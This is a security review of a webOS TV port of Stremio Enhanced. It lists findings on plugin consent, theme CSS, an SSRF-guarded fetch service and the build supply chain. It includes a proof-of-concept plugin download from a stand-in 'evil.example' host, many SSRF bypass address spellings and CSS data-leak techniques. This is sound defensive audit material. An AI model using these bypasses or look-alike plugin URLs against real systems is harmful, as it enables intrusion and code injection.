# SECURITY_REVIEW.md - Stremio Enhanced TV 1.3.0 (webOS port)

Reviewer: Cybersecurity Lead (final gate). Date: 2026-12-05. Scope: the code and build output in this repository, not the documents.

## Verdict: PASS WITH FIXES (initial). After the re-check at the end of this file the final verdict is PASS.

No critical or high finding. There is no backdoor, no secret in the tree or in the full git history, no new telemetry, and no third-party host beyond the documented ones. The webOS service SSRF defenses held against every bypass I tried that applies to a real deployment.

Three medium findings weaken the "consent before executing code" promise of SPEC 6.1 in ways the spec did not intend:

- **SEC-1:** the "In registry" badge can be forged.
- **SEC-2:** a plugin update can skip the "not in registry" warning.
- **SEC-3:** the whole mod manager is exposed on `window`, so any script can install persistent plugins without a consent dialog.

Fix these three before the user installs a third-party plugin from outside the marketplace. They are small changes. None blocks sideloading the app for personal use if the user only installs plugins they have read.

### Method and evidence base

- Read SPEC 6, DEVIATIONS, SPIKE, TEST_REPORT. Then read all of `src/core`, `src/ui`, `src/entry.ts`, `src/boot`, `tools`, `patches`, `webos`.
- Built output: I copied the fresh `dist/ipk/io.unofficial.stremioenhancedtv_1.3.0_all.ipk` (sha256 `cf808d02da866bc20e3c88745f619e0f510b4c187c9bb34fc2164bf8b965bc47`, built 17:58) and extracted it to a scratch folder. I also kept the tester's earlier extraction (17:18). The shipped `fetcher.js`, `index.html` (CSP), `gate.js` and `main.js` are byte-identical across the two. `enhanced-tv.js` differs, because the frontend changed in commit d6177f6. I re-checked the new one: 0 `eval(`, 0 `new Function`, and only the documented URLs.
- Git history: `git log -p --all` is 125,843 lines, scanned with token, key, email and path patterns (19 commits, one author, no other branches).
- Own tests, run on Node 22.20 (scratch folder, not committed):
  - `scratchpad/sectest/ssrf.cjs`, run against `webos/service/fetcher.js` with the real `createHandlers({https, lookup})`: 127 assertions (126 pass, 1 flagged gap = SEC-6).
  - `scratchpad/sectest/poc.mjs`: bundles the real `modManager.ts` and shows SEC-1 and SEC-2.
  - `scratchpad/sectest/sha.mjs`: shows SEC-5.
- I could not test on a physical TV. Anything that depends on webOS Luna ACLs is marked as unverified.

---

## Findings

### SEC-1 - medium - The "In registry" badge is decided by file name only, so a URL on any host can show it

- **Owner:** backend (`src/core/modManager.ts`).
- **Location:** `modManager.ts:71-78` (`findRegistryEntry`), `:147-156` (`registryInfo`), `:217` (called from `download()`), shown in `src/ui/modsui.ts:58-66`.
- **Exploit:** the registry match compares only the basename of the download URL. An attacker who gets the user to type `https://evil.example/x/AnySkip.plugin.js` into "Install plugin from URL" gets the green "In registry" badge and the registry version. The extra "You typed this URL..." note is a soft yellow line, not the red "NOT IN THE REGISTRY" warning. The badge therefore gives false assurance for arbitrary code that will run with the Stremio session.
- **Evidence (PoC with the real module):** `download('https://evil.example/path/good.plugin.js')` against a registry that lists `https://github.com/good/repo/releases/download/v2/good.plugin.js` returned `inRegistry: true, registryVersion: 2.0.0`.
- **Fix:** mark `inRegistry` only when the full normalized download URL (`u.href`) equals `entry.download`, ignoring the fragment. Marketplace installs pass the registry's own URL, so they still match. A same-name URL from another host must show the red warning. Apply the same rule in `checkUpdate` (SEC-2).

### SEC-2 - medium - A plugin update from the plugin's own `updateUrl` skips the "not in registry" warning when it claims the registry's version number

- **Owner:** backend (`modManager.ts`) plus a one-line frontend change (`modsui.ts`).
- **Location:** `modManager.ts:264-289` (`checkUpdate` fetches `installed.updateUrl`, which is taken from the plugin's own metadata, then calls `registryInfo` by basename), `src/ui/modsui.ts:129` (`notRegistry = registryVersion !== next.version`), `:141-146` (the registry-style dialog has no `focusButton`, so it focuses "Update", the primary button).
- **Exploit:** a plugin installed from the registry is later served from its declared `updateUrl`. If that host is compromised, or the plugin was installed from a look-alike URL (SEC-1), the new code only has to put the registry's current version string in `@version`. The warning is then skipped, the dialog shows the lighter "Update" screen, and the default focus is on "Update". The registry's `download` URL is never compared, and neither is the update content or hash.
- **Evidence (PoC):** after installing v1.0.0 and updating from `https://updateurl-host.example/good.plugin.js` declaring `@version 2.0.0`, the result was `inRegistry: true, registryVersion: 2.0.0, next.version: 2.0.0`, so no warning.
- **Fix:**
  1. Treat an update as registry-approved only when `updateUrl` equals the registry entry's `download` URL (full URL, as in SEC-1).
  2. Otherwise always show the verbatim M22 warning, with default focus on No/Cancel.
  3. Set `focusButton: 1` on the non-warning update dialog too, so every code-changing confirm defaults to Cancel.
  4. Optional: bind `updateUrl` to the host of `installedFrom`.

### SEC-3 - medium - `window.EnhancedTV.core` hands every script on the page an install-without-consent API

- **Owner:** backend (`src/core/index.ts:80-85`).
- **Location:** `win.EnhancedTV = Object.assign(existing, { ..., core })`. `core.mods.install(pending)` and `core.mods.applyUpdate(u)` perform no consent. The consent lives only in the UI layer (`modsui.ts`).
- **Exploit:** consent is a UI convention, not an enforced gate. Any code that runs in the page can call `EnhancedTV.core.mods.download(url,'plugin')`, then `.install(p)`, then `.setPluginEnabled(f,true)`. The code then runs on every boot. Plugins already have arbitrary JS (upstream trust model), but upstream does not hand out a persistence API for adding more code. If any future XSS or a compromised theme or addon page gets JS execution, it becomes a persistent implant instead of one-session code. It also lets one plugin install a second, hidden plugin without the user ever seeing a consent dialog.
- **Evidence:** only the test suites use `window.EnhancedTV.core` (`tests/e2e/player.mjs:18,272`, `mods.mjs:437`). No stremio-web patch uses it (P7 and P8 use only `openExternal`, `uiScale`, `reapplyScale`).
- **Fix:**
  1. Remove `core` from `window.EnhancedTV`. Keep it in module scope. Tests can read it behind a build flag or a test-only hook that is absent from the production bundle.
  2. Defense in depth: make `install` and `applyUpdate` require an opaque, single-use token that only `installWithConsent` and `runUpdate` obtain after the dialog resolves with "install".

### SEC-4 - low - Themes are not integrity-bound, and theme CSS can restyle or hide the consent dialog

- **Owner:** frontend (`src/ui/theme.ts`, `src/ui/overlays.ts`) plus the CSP in the P9 patch / `index.html` (backend).
- **Location:** `src/ui/theme.ts:14` (`style.textContent = mod.source`), CSP `style-src ... https:`, `font-src ... https:`.
- **Exploit and impact:**
  1. A theme containing `@import url(https://x/live.css)` loads mutable remote CSS on every boot. `style-src https:` allows it. The SHA-256 the user approved covers only the local file.
  2. The theme `<style>` is forced to be the last element of `<head>` (`keepThemeLast`), so it can override anything, including the consent dialog: `#etv-consent-sentence{display:none}`, recolouring the red "Not in registry" badge, or hiding Cancel.
  3. With `img-src *` and `font-src https:`, CSS can beacon attribute values with `url()`, and can leak page text characters through `unicode-range` font fetches. Impact is limited: `authKey` is not in the DOM or in text, only in `localStorage`, and CSS cannot read that. Visible text such as the account name or addon URLs could leak.
  4. Themes cannot run JS, so this is a deception and privacy issue, not code execution.
- **Fix:**
  - Render the Enhanced dialogs, at least `consent`, `consent-theme` and `update-confirm`, inside a Shadow DOM root. `attachShadow` exists in Chromium 79 and the page theme cannot style into it.
  - Reject `@import` and absolute `url(http...)` in theme source at install, or at least list the remote URLs in the theme confirm.
  - Optionally limit `style-src` and `font-src` `https:` to `https://fonts.googleapis.com https://fonts.gstatic.com`. This may break themes that load other hosts, so it is the user's choice.

### SEC-5 - low - The SHA-256 on the consent screen is not the hash of the stored code for BOM or non-UTF-8 files

- **Owner:** backend (`src/core/net.ts:59-72`, `modManager.ts:225-243`).
- **Evidence (`sha.mjs`):** the direct path hashes the raw bytes (`net.ts`, `sha256Hex(bytes)`) but returns `TextDecoder('utf-8').decode(bytes)`, which strips a UTF-8 BOM and replaces invalid bytes with U+FFFD. `install()` and `applyUpdate()` then hash `utf8(text)`. For a file starting with EF BB BF, or containing an invalid byte, the hash shown differs from the hash stored (`shown==stored? false`). The source shown by "View Source" and the code executed are the same string, so there is no code-substitution risk. The issue is only that the displayed fingerprint does not match what the user would compute with `sha256sum` against the stored record, or against the later "installed" hash in the update dialog.
- **Fix:** hash the exact string that is stored and executed (`sha256(utf8(text))`) everywhere, and show the raw-byte hash only as an extra line. Or use `new TextDecoder('utf-8', {fatal:true, ignoreBOM:true})` and fail on invalid UTF-8.

### SEC-6 - low - A few non-public IPv6 and IPv4 ranges are missing from the service blocklist

- **Owner:** backend (`webos/service/fetcher.js:88-113`).
- **Evidence (`ssrf.cjs`):** these were NOT blocked: `[::ffff:0:127.0.0.1]` (SIIT, `::ffff:0:0/96`), `[64:ff9b:1::/48]` (local-use NAT64), `2001::/32` (Teredo), `100::/64` (discard), `2001:10::/28`, `3fff::/20` (documentation), and `192.88.99.0/24` (old 6to4 relay anycast).
- **Exploit:** none realistic. They only matter if the TV's network has an SIIT or NAT64 gateway that translates to a private host, and the attacker also controls a URL the user installs from. The main ranges are all blocked, and DNS answers are blocked across the board.
- **Fix:** switch IPv6 to an allow-list: accept only `2000::/3`, minus `2001::/23`, `2001:db8::/32`, `3fff::/20`, and keep the existing embedded-IPv4 check for 6to4 (`2002::/16`). Add `192.88.99.0/24` to `isBlockedIPv4`.

### SEC-7 - low - The service methods are declared `public: true`, so any app on the TV may be able to call `fetchText` as a GET proxy (unverified)

- **Owner:** backend (`webos/service/services.json`).
- **Location:** both `ping` and `fetchText` have `"public": true`.
- **Reasoning:** webOS needs this so the web app can reach its own service over the public bus. Other installed apps may also call it with `luna://io.unofficial.stremioenhancedtv.service/fetchText`. It is a GET-only, public-https-only, 2 MiB, text-only fetcher with a concurrency cap of 4. It cannot reach the LAN or loopback and returns no cookies or headers. The worst case is another app using the TV's IP to fetch public text. A browser page cannot call Luna. I cannot confirm the ACL behaviour without a TV.
- **Fix:** accept the risk and document it, or test on the TV whether the call still works with the method not public plus `requiredPermissions` / ACG for the app. If the TV log shows a denial, follow DEVIATIONS item "requiredACG" first.

### SEC-8 - low - Update checks fetch plugin-declared URLs automatically, without any consent

- **Owner:** frontend triggers it (`src/ui/settings.ts:189`, called from `wireUpdate` on every list render), backend performs it (`modManager.ts:264-289`, `net.ts:59`).
- **Exploit:** opening Settings, Plugins makes the TV fetch every installed mod's `updateUrl` (a URL the plugin author chose). The response is only parsed, and nothing runs, so this is not code execution. It is an unprompted outbound request to an author-chosen host (tracking: IP, time). On the direct path, `fetch(..., {redirect:'follow'})` follows a redirect to `http://192.168.x.x/...` and sends a blind GET before `net.ts` rejects the final URL, because a browser cannot stop a redirect without losing the Location.
- **Impact:** a plugin must already be installed, and it can do the same itself. This is upstream's behaviour, so it is not a regression.
- **Fix:** check for updates only on an explicit user action, or restrict `updateUrl` to the host of `installedFrom` plus `raw.githubusercontent.com`, `github.com` and `objects.githubusercontent.com`.

### SEC-9 - low - Installing over an installed file name does not say it replaces code

- **Owner:** frontend (`src/ui/modsui.ts:56-78, 92-112`).
- **Detail:** `install()` overwrites an existing record with the same file name. The consent dialog does not mention that a plugin is already installed, or the old source URL and hash. SPEC 6.1 says "Updates show old -> new hash"; this overwrite path does not.
- **Fix:** if `core.mods.get(fileName)` exists, add "Replaces installed version from <old URL> (sha <old>)" to the consent and focus Cancel (already the default for plugins).

### SEC-10 - low - Build supply chain: the Docker image is pinned by tag only, and some dependency scripts run

- **Owner:** backend (`tools/build-core.mjs:13, 65`, `tools/core/build-core.sh`).
- **Good:**
  - The `stremio-core` source is cloned at tag `stremio-core-web-v0.69.5` and the `HEAD` commit is asserted to be `feff147bc1be...`. I confirmed `.work-core/src` is at exactly that commit.
  - `cargo build --locked` is used.
  - wasm-bindgen is derived from `Cargo.lock`: 0.2.121, installed with `cargo install --locked --version`.
  - The core output is cached by tag plus a recipe hash.
- **Gaps:**
  1. `RUST_IMAGE = 'rust:1.95'` is a mutable tag. The local image digest is `sha256:f49565f1...67c3`.
  2. `rustup target add wasm32-unknown-unknown` downloads from `static.rust-lang.org` at build time. It is signature-checked by rustup.
  3. `npm ci` for `stremio-core-web` (babel tooling) is run without `--ignore-scripts`.
  4. The rebuilt wasm has no pinned expected hash. `diffAgainstNpm` checks API shape only, so a changed toolchain can silently change the binary.
- **Fix:** use `rust:1.95@sha256:f49565f1...`; add `--ignore-scripts` to that `npm ci` (babel does not need scripts); record the expected `wasmSha256` in the repo and compare after a rebuild, or at minimum fail loudly when it changes.

### SEC-11 - low (privacy, only if the repo or IPK is ever shared) - The user's Windows account name and e-mail are in the git history

- **Owner:** tester/backend (docs), user decision.
- **Evidence:**
  - Committed `TEST_REPORT.md` (and earlier commits) contained an absolute local path with the Windows account name (test evidence lines AC-X2b and AC-B-chk).
  - All 19 commits carried the author's personal name and e-mail.
  - `.work-build.log` and the `.work*` folders also hold the path, but they are git-ignored by `*.log` and `.work*`.
  - The IPK and `dist/` contain none of these: `grep` over both IPK extractions found no account name, e-mail, `C:\Users`, `/Users/` or repo path.
- **Fix:** if this is ever published, scrub the path in `TEST_REPORT.md` (or rewrite history) and decide on the author e-mail (a `noreply` address). No action is needed for a private repo. **Resolved for the public release:** the public repository starts from a fresh history with a GitHub `noreply` author, and the paths were scrubbed.

### SEC-12 - info - CSP review

Shipped value (identical to SPEC 6.7, verified in `dist` `index.html`):

```
default-src 'self' file:; script-src 'self' file: blob: 'unsafe-inline' 'unsafe-eval' 'wasm-unsafe-eval'; worker-src 'self' file: blob:; style-src 'self' file: 'unsafe-inline' blob: https:; img-src * data: blob:; media-src * data: blob:; connect-src * data: blob:; font-src 'self' file: data: https:; frame-src https://www.youtube.com https://www.youtube-nocookie.com; object-src 'none'; base-uri 'none'; form-action 'none'
```

- **`script-src 'unsafe-inline' 'unsafe-eval'`:** justified for upstream plugin parity. Plugins are injected as inline `<script>` text, and AniSkip uses eval-style execution. These two keywords mean the CSP gives no XSS protection against injected inline script. The real defense is that the code inserts text only, never HTML (see "Verified secure"). Remote script origins are still blocked, so `<script src=https://...>` fails.
- **`'wasm-unsafe-eval'`:** Chromium 79 does not know this keyword and logs `invalid source` (seen in SPIKE). It is harmless because `'unsafe-eval'` already allows WASM compilation on 79. It is only needed for newer engines.
- **Not supported or ignored on Chromium 79 in a `<meta>` CSP:** `frame-ancestors`, `report-uri`, `report-to`, `sandbox`. The app is the top-level page, so `frame-ancestors` is moot. `base-uri 'none'`, `form-action 'none'` and `object-src 'none'` are enforced (CSP2, tested by AC-X2b).
- **`connect-src *`:** required, because addons and streaming servers are user-chosen URLs.
- **Candidate tightening (all optional, and need a retest, because they can break upstream plugins or themes):**
  1. Drop `blob:` from `script-src`. It is probably not needed because `worker-src blob:` covers the core worker. Test this on the TV first.
  2. Restrict `style-src https:` and `font-src https:` to Google Fonts hosts (see SEC-4).
  3. Add `manifest-src 'none'` and `media-src` as needed. This is cosmetic.

### SEC-13 - info - Deep links and launch parameters

- **Location:** `src/core/platform.ts:97-107`, `src/ui/update.ts:46-62`.
- **Behaviour:** `handlesRelaunch` means any app on the TV can launch this app with `target` / `url` / `contentTarget`.
  - Only whitelisted routes (`detail|discover|library|search|board|calendar|addons|player|settings`) and a strict character set (`SAFE_PATH`) are accepted.
  - An `http(s)://.../manifest.json` or `stremio://.../manifest.json` link is turned into `#/addons?addon=<encoded>`, which opens Stremio Web's own add-on confirm dialog.
  - A deep link cannot install a plugin or theme, and it cannot reach `mods.install`.
  - `http:` add-on URLs are allowed, as in upstream and for LAN servers.
- **Verdict:** acceptable. The residual risk is a hostile app prompting the user to add an add-on, which Stremio asks the user to confirm.

### SEC-14 - info - `npm audit`

- `npm audit --omit=dev` at the repo root reports 9 findings (7 moderate, 2 high), all under `node_modules/@webos-tools/cli/node_modules/*`. The packages are `brace-expansion`, `js-yaml`, `minimatch`, `glob`, `rimraf`, `eslint`, `file-entry-cache`, `flat-cache` and `jasmine`.
  - Root `package.json` has **no runtime dependencies**. They show up under `--omit=dev` only because npm does not tag those nested copies as dev. Nothing ships in the IPK: the IPK holds the stremio-web bundle, `enhanced-tv.js`, `gate.js` and the service files. The service has no dependencies and requires only the platform-provided `webos-service`.
  - Reachability in the TV app is therefore nil. They are build-host tooling on the user's own PC, running only on files the user controls.
- `npm audit` including dev dependencies: 17 findings (2 critical: `cross-spawn` 7.0-7.1 Windows argument injection, `proxy-addr` IP spoofing; 5 high including `tar`). All are inside `@webos-tools/cli` (ares-package/ares-install). Those paths take no remote input in this workflow. Optionally run `npm audit fix` for the non-breaking ones, or pin a newer `@webos-tools/cli` when one exists.
- Install scripts: the root lockfile has `hasInstallScript` only for `esbuild` (needed), `@webos-tools/cli` `cpu-features` and `ssh2`. All 505 lockfile entries are pinned with `resolved` and `integrity`.
- stremio-web build:
  - It uses `pnpm install --frozen-lockfile` (pnpm 11.8.0, pinned) with the upstream `pnpm-lock.yaml`.
  - The git dependencies are fixed by commit: `stremio-translations@792d3a3`, `spatial-navigation@64871b1`, `nodejs-langs@e5a3af7`, `vtt.js@84d33d1`. Only `stremio-translations` has a lockfile integrity hash; the others are `gitHosted` without one, so they rely on the immutable commit id.
  - Two release tarballs (`libass-wasm`, `hls.js`) carry integrity hashes.
  - `strictDepBuilds:false` only stops pnpm from failing on ignored build scripts; I did not verify pnpm 11's exact default for unapproved scripts, and the one known script (core-js banner) is harmless.
  - `pnpm add core-js@3.49.0` re-resolves that one package outside the frozen lockfile, but it is pinned to an exact version.

### SEC-15 - info - Licensing (not a blocker for personal use)

- `upstream/stremio-web` is GPL-2.0-only. The IPK is a GPL-2.0 derivative, and `THIRD_PARTY_NOTICES.txt` (generated into the IPK) says so and says it is not for redistribution without the source. Good.
- The backend-flagged `@stremio/themes@2.0.2` is **GPL-3.0-only**. GPL-2.0-only and GPL-3.0-only code cannot be combined into one distributed work. This conflict is already present upstream (stremio-web depends on it), and the notices list it.
  - For personal use there is no distribution, so no issue.
  - For redistribution, ask Stremio's licensing position first, or drop the theme CSS dependency.
- `@stremio/libass-wasm` carries LGPL-2.1+ (and others), which is acceptable with source offered.
- The MIT notice for Stremio Enhanced (REVENGE977) is included.
- The root `package.json` says `GPL-2.0-only`, which is consistent.
- "Stremio" is a trademark. The title and icons are marked unofficial.

### SEC-16 - info - Residual trust-model facts (inherent to upstream, not regressions)

- A plugin can read `localStorage.profile` (the authKey) directly, and can call `window.core` / `window.services.core`, the same as upstream. The consent text warns about this. This is by design.
- The global `window.StremioEnhancedAPI.getSetting(plugin, key)` accepts any plugin name, so a plugin can read or write other plugins' settings (upstream behaviour). The scoped wrapper in `plugins.ts` only pre-binds its own name.
- Plugins can call `showAlert` / `showPrompt`, so a plugin can phish with a native-looking dialog. That is inherent to running arbitrary plugin code.
- The registry is fetched from the `main` branch of a third party's GitHub repository and is not pinned or hashed, so a registry compromise would ship "In registry" plugins. It is mitigated only by the consent dialog and source view. A future hardening step is a per-entry SHA-256 in the registry, checked at install.

---

## Verified secure (with evidence)

### 1. Plugin and theme trust

- **Consent on every install path.**
  - Marketplace install (`settings.ts:339`), install from URL (`modsui.ts:115-122`) and update apply (`modsui.ts:125-162`, called from `settings.ts:186`) all go through `installWithConsent` / `runUpdate`.
  - The only callers of `mods.install` and `mods.applyUpdate` in the UI layer are `modsui.ts:105` and `:154`, both after the dialog.
  - Deep links cannot install mods (SEC-13).
  - Nothing re-downloads plugin code on boot: `loadEnabledPlugins` reads the stored source from IndexedDB.
  - A registry change cannot change installed code: only the marketplace list.
  - Caveat: SEC-3 means the guarantee holds against the UI, not against page scripts.
- **The consent dialog is as specified.**
  - It shows name, author, version, source URL, SHA-256, size, the registry badge, the exact sentence, and Install / View Source / Cancel.
  - Default focus is Cancel (`focusButton: 2`) and Back resolves to cancel.
  - Not-in-registry shows the red warning (when the badge is honest, see SEC-1).
  - View Source loops back to the consent.
- **Source view equals executed bytes.** `pending.source` (the decoded string) is what the viewer shows, what `install()` stores after `parseMetadata`, and what `buildScopedScript` executes (`plugins.ts:111`). There is no second download between consent and install. The hash caveat is SEC-5.
- **Plugin wrapper (`plugins.ts:10-100`).**
  - The plugin name goes into the script as `JSON.stringify` literals, and the `sourceURL` is sanitized with `[^A-Za-z0-9._-]` -> `_`.
  - The wrapper exposes only the upstream API surface, and the scoped player/settings functions bind the plugin name.
  - It adds no privilege beyond upstream, except the SEC-3 `EnhancedTV.core` object.
- **Install limits.**
  - File names are validated with `[A-Za-z0-9._-]+`, the right extension, no `..`, and no leading dot (`validateFileName`).
  - Size is capped at 2 MiB in the client and in the service.
  - Only `https:` is accepted, in `net.ts`, `modManager.download` and the registry normalizer.
  - Registry entries with non-https `download` or `preview` are dropped (`normalizeRegistry`).
- **Plugin settings** reject `__proto__`, `constructor` and `prototype` keys and deep-copy values through JSON.

### 2. XSS and injection

- `grep` over `src/`: `innerHTML` appears once, in `dom.ts:49` (`staticHtml`). Every call site passes static markup: SVG icons and constant strings (`settings.ts:150,156,260,326,399,603`). No `outerHTML`, `insertAdjacentHTML`, `document.write`, `eval(`, `new Function`, or `srcdoc` in `src/`. The built `enhanced-tv.js` has 0 `eval(` and 0 `new Function`.
- All registry and plugin strings reach the DOM through `h()` with `text:` (`textContent`) or `createTextNode`: names, descriptions, authors, versions, URLs, schema labels and descriptions, release notes (`<pre>` with `text:`). There is no `marked` and no Markdown rendering, so nothing is interpreted as HTML. `h()` never uses inline `on*` attributes.
- Images: `preview` is allowed only when `https?://`, and is set via `src` with `referrerPolicy='no-referrer'`. `javascript:` or `data:` previews are rejected. External links go through `openExternalWithConfirm` (http/https only, shown first), and `platform.openExternal` re-checks the scheme before the Luna `launch`.
- Deep links: route whitelist plus `SAFE_PATH`, `encodeURIComponent` for the addon parameter (see SEC-13).

### 3. webOS service (tests in `ssrf.cjs`, 126 of 127 pass)

All of these were blocked with no outbound request made:

- **IPv4 literals in any spelling:**
  - decimal `2130706433`
  - octal `017700000001` and `0177.0.0.1`
  - hex `0x7f000001` and `0x7f.1`
  - short `127.1`
  - `0`, `0.0.0.0`
  - full-width digits and ideographic dots
  - `127.0.0.1.:443`
  - all the standard private, CGNAT, link-local (including `169.254.169.254`), benchmarking, TEST-NET and multicast/reserved ranges
- **IPv6 literals:**
  - `::`, `::1`, `0:0:0:0:0:0:0:1`
  - IPv4-mapped (`::ffff:127.0.0.1`, `::ffff:7f00:1`, `::ffff:c0a8:101`, `::ffff:a9fe:a9fe`)
  - IPv4-compatible (`::127.0.0.1`, `::7f00:1`)
  - NAT64 `64:ff9b::/96`
  - 6to4 `2002::/16` with embedded private IPv4
  - ULA `fc00::/7`, link-local `fe80::/10`, site-local, multicast, documentation
- **Host names:** `localhost`, `LOCALHOST`, `localhost.`, `*.localhost`, `*.local`, `*.home.arpa`, `*.internal`, and single-label names. `[::]` is blocked.
- **DNS:** names resolving to loopback, private, metadata, ULA, link-local or IPv4-mapped addresses, in single, mixed (public + private, both orders) and empty/garbage answers, for both `all:true` and single-address lookups.
- **DNS rebinding:** the connection uses the address validated inside `lookup`. A lookup that would answer private on a second call is never consulted a second time (1 call, connected to the validated public address). A real Node `https`/`net` test (a TCP server on 127.0.0.1) counted **0 connections** for a name that resolves to loopback, for `127.0.0.1`, and for `[::ffff:127.0.0.1]`.
- **Redirects:** each hop goes through `parseHttpsUrl` and the same host checks. Redirects to `http:`, `file:`, `https://127.0.0.1`, `[::1]`, `169.254.169.254`, `localhost`, decimal IP, mapped IPv6, credentials URL, or a name resolving to a private address were all refused after exactly one request. Relative redirects work and the cap is 5 hops (6th request is refused with `TOO_MANY_REDIRECTS`).
- **Input and scheme:** `http:`, `ftp:`, `file:`, `javascript:`, `data:`, `blob:`, schemeless, and `user:pass@` URLs are rejected. Non-string, empty and over-2048-character inputs are rejected, as is a missing payload.
- **Limits:**
  - chunked body over 2 MiB: `TOO_LARGE`
  - declared `Content-Length` over cap: `TOO_LARGE`
  - lying Content-Length: `TOO_LARGE`
  - total 15 s timer is a hard deadline, including slow-drip bodies and never-ending bodies (tested with 150-200 ms timers)
  - 5th concurrent request returns `BUSY`, and slots are released afterwards
  - NUL bytes return `NOT_TEXT`
  - non-2xx returns `HTTP` with status
- **Request and response hygiene:** the outgoing headers are exactly `Accept, Accept-Encoding: identity, Connection: close, User-Agent` (no cookies, no Authorization, no forwarded headers). The response object carries only `returnValue, status, finalUrl, contentType, bytes, sha256, text`. `index.js` and `fetcher.js` contain no `console.*` calls, and `errorResponse` returns generic messages without the URL. Upstream error text does not leak the URL, and `?token=SECRET` did not appear in any response.
- **Surface:** `services.json` exposes only `ping` and `fetchText`; there is no file or exec method (the ACL question is SEC-7).
- `fetcher.js` in the IPK is byte-identical to `webos/service/fetcher.js`.

### 4. Data handling and telemetry

- No `authKey` / `localStorage.profile` reference anywhere in `src`. The only `ctx` read is `ctx?.profile?.settings?.subtitlesLanguage` (`player.ts:499`). `stremio.ts` states and implements that it never reads the profile. Diagnostics show model, firmware, Chromium, runtime and version only.
- `SENTRY_DSN: null` in P1, and the string `sentry` is absent from the whole IPK. No `gtag`, `mixpanel`, `hotjar`, `segment` or `doubleclick` script URLs. The stremio-web bundle contains only Stremio's own hosts (`strem.io`, `stremio.com`, `yt.strem.io`, zendesk help, gravatar).
- `enhanced-tv.js` contacts only `raw.githubusercontent.com` (registry JSON, version file), `api.github.com` (release notes) and `github.com` links. The service only fetches URLs the app asks for.
- The rebuilt `stremio_core_web_bg.wasm` contains only Stremio hosts (`api.strem.io`, `v3-cinemeta.strem.io`, `opensubtitles-v3.strem.io`, `watchhub.strem.io`, `www.strem.io`, `link.stremio.com`, `likes.stremio.com`, `caching.stremio.net`, `cinemeta-catalogs.strem.io`). No new endpoint.
- Updater: `updater.ts` fetches a version string (regex-validated `^v?\d+(\.\d+){0,3}$`, 1 KiB cap) and release notes (plain text). It executes nothing and installs nothing ("TV port cannot install updates").
- Player network use: `/stats.json` on the stream's own server (hash-path regex), subtitle URLs chosen by the user's addons, HLS playlists of the user's streaming server. No new third-party host.

### 5. Build output

- `index.html` has no remote `<script>`, and P9 removed the Google cast and Apple sign-in scripts (also asserted by `build-web.mjs`).
- The IPK holds 39 files. No source maps, no `.env`, no keys, no absolute paths or user name (grep over `data/` and `control/`). `control` shows `Maintainer: N/A <nobody@example.com>`, so no personal data. `appinfo.json` has no extra permissions.
- The package's launch is `type: web`, `main: index.html`, `disableBackHistoryAPI: true`, `handlesRelaunch: true`.

### 6. Secrets

- Full history scan: no GitHub/Slack/AWS/Google/OpenAI-style tokens, no private key blocks, no `password|secret|api_key|token = "..."` assignments, no `Bearer` values. The only `AKIA/ghp_` regex hit is the tester's own scanner pattern list.
- No `.env`, `.pem`, `.key`, `.ipk` or secret-named files are tracked. `.gitignore` covers `.env`, `.env.*`, `dist/`, `.work/`, `.work-core/`, `.work79/`, `*.ipk`, `*.log`, test artifacts.
- No file was ever deleted in the history (`git log --diff-filter=D` is empty). The two `CredentialsTextInput` files that match a filename search are Stremio Web UI components, not credentials. The working tree has uncommitted test changes by the tester (not part of this review's commit).
- The one privacy item is SEC-11.

### 7. Supply chain (positive findings)

- Lockfiles exist: root `package-lock.json` (505 entries, `resolved` + `integrity`), `tests/package-lock.json`, `tests/old-engines/*/package-lock.json`, upstream `pnpm-lock.yaml`. Build uses `frozen-lockfile` and a pinned pnpm version.
- Core source commit-asserted, cargo `--locked`, wasm-bindgen pinned by `Cargo.lock` (see SEC-10 for the remaining gaps).
- Patches: P1-P9 and P10 do what DEVIATIONS says. P4 only changes platform detection, P5 starts the core worker from a Blob, P6 wraps `new URL` in try/catch, P7 routes `window.open` through `EnhancedTV.openExternal` (which asks first), P8 reads the UI scale, P9 strips cast and Apple scripts and adds the CSP, gate and bundle. None adds network calls or removes a Stremio safety check. The `window.open` fallback in P7 applies only when `EnhancedTV.openExternal` is missing.

### 8. SPEC 6.9 checks

- P6 and the other patches do not widen behaviour beyond SPEC 1.8 (read in full above).
- `window.EnhancedTV.openExternal` always shows the confirm first: `ui/index.ts:38-43` replaces it with `openExternalWithConfirm`, and P7 calls it at use time. The boot default in `core/index.ts` (no confirm) is only used before the UI starts.
- No `eval` in enhanced-tv's own code (grep and bundle check).

---

## Fix list for the owners

| ID | Severity | Owner | One-line action |
|---|---|---|---|
| SEC-1 | medium | backend | Compare the full download URL, not the basename, before showing "In registry". |
| SEC-2 | medium | backend + frontend | Require `updateUrl == registry download URL` for the lighter update dialog, always default focus to Cancel/No. |
| SEC-3 | medium | backend | Remove `core` from `window.EnhancedTV`, and gate `install`/`applyUpdate` behind a consent token. |
| SEC-4 | low | frontend (+ backend for CSP) | Shadow-DOM the consent dialogs, reject `@import` in themes, optionally narrow `style-src`/`font-src`. |
| SEC-5 | low | backend | Hash the exact string that is stored and executed. |
| SEC-6 | low | backend | IPv6 allow-list `2000::/3`, add `192.88.99.0/24`. |
| SEC-7 | low | backend | Verify the `public` ACL on the TV, document the open-proxy limit. |
| SEC-8 | low | frontend + backend | Do not auto-fetch `updateUrl` on render. Check on demand, or restrict hosts. |
| SEC-9 | low | frontend | Consent shows "replaces installed version" with old URL/hash. |
| SEC-10 | low | backend | Pin the Docker image by digest, `--ignore-scripts`, record the expected wasm hash. |
| SEC-11 | low | tester/user | Scrub the user path in `TEST_REPORT.md` and decide on the author e-mail before any sharing. |
| SEC-12 to SEC-16 | info | none | CSP notes, deep links, `npm audit`, licensing, residual trust facts. |


---

# Re-check (HEAD 9b90c1d: backend cb91367, frontend 133e38b and 9b90c1d)

**Final verdict: PASS.** Seven findings are FIXED. SEC-7 and SEC-8 are PARTIAL (residual risk is low and documented). SEC-3 is FIXED as scoped, with an inherent residual (SEC-18). Two new low/info findings (SEC-17, SEC-18) and a few info notes follow. Nothing blocks sideloading for personal use.

Method: code reading plus Node-only tests (no browsers, no changes to `dist/` or `.work/`). All scripts are in `scratchpad/sectest/`:
- `ssrf.cjs`: 127 assertions, run against the new `fetcher.js`.
- `v6.cjs`: the IPv6 allow-list and the caller check.
- `poc2.mjs`: bundles the real new `modManager.ts` (SEC-1, 2, 3, 5, 8).
- `poc3.mjs`: SEC-17.
- `th.mjs`: 50 theme-sanitizer cases against the real `theme.ts`.
- `tt.cjs`: Sucrase and `new Function` behaviour.

## Status per finding

| ID | Status | Evidence |
|---|---|---|
